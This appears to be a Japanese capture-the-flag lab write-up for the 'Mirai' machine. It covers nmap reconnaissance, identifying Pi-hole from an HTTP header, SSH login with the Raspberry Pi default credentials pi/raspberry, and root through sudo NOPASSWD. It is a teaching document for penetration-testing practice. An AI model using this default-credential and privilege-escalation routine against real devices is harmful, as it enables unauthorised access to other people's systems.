# Mirai

| | |
|---|---|
| OS | Linux (Raspbian / Raspberry Pi) |
| Difficulty | Easy |
| 攻略日 | 2022-08-19 |
| 主要テクニック | Pi-hole の特定 / Raspberry Pi デフォルト認証情報 / sudo NOPASSWD: ALL による権限昇格 |

> 注記: このページはスクリーンショットなし（テキストメモのみ）です。

## Recon

### nmap

```
$ sudo nmap -sS -sV -sC -A 10.10.10.48
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.7p1 Debian
53/tcp open  domain  dnsmasq 2.76
80/tcp open  http    lighttpd 1.4.35
```

SSH(22)、DNS(53, dnsmasq)、HTTP(80, lighttpd)。dnsmasq + lighttpd の組み合わせは Pi-hole を示唆する。

### Pi-hole の特定

```
$ whatweb 10.10.10.48
http://10.10.10.48 ... UncommonHeaders[x-pi-hole], lighttpd[1.4.35]
```

レスポンスに `X-Pi-hole: A black hole for Internet advertisements.` ヘッダ。Pi-hole 確定＝土台は Raspberry Pi。

> 補足: dnsmasq+lighttpd と `X-Pi-hole` ヘッダから Raspberry Pi OS と特定できる。OSが分かれば既定アカウントを起点にできる。

## Foothold

### デフォルト認証情報でSSH

Raspberry Pi OS の初期アカウント `pi` / `raspberry` で SSH ログイン。

```
$ ssh pi@10.10.10.48   # password: raspberry
pi@raspberrypi:~ $ id
uid=1000(pi) gid=1000(pi) groups=...,27(sudo),...
```

> 補足: Raspberry Pi OS は既定が `pi` / `raspberry`。製品を特定したら既定認証情報を必ず試す。

## Privilege Escalation

```
$ sudo -l
User pi may run the following commands on localhost:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
```

`pi` は NOPASSWD で全コマンドを root 実行できる。

```
$ sudo su
root@raspberrypi:/home/pi# id
uid=0(root) gid=0(root) groups=0(root)
```

即 root。

> 補足: `(ALL) NOPASSWD: ALL` は実質root。ログインできた時点で昇格は完了している。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

> 補足: root.txt は通常の場所になく、取り外されたUSB（`/media/usbstick`）の痕跡復元が必要。消えたファイルも痕跡から辿る発想の練習になる。

## Lessons Learned

- サービス構成やカスタムHTTPヘッダ（`X-Pi-hole` など）から、土台のOS・製品を特定する。製品が分かれば既定認証情報という最短ルートが見える。
- 既定認証情報（`pi:raspberry` 等）は、製品特定後に必ず試す定番の初手。
- `sudo -l` の `NOPASSWD: ALL` はログイン＝root。権限昇格の確認は最優先で行う。
- flagが通常の場所にない場合、削除・取り外されたストレージの痕跡復元というフォレンジック的アプローチも選択肢に入る。
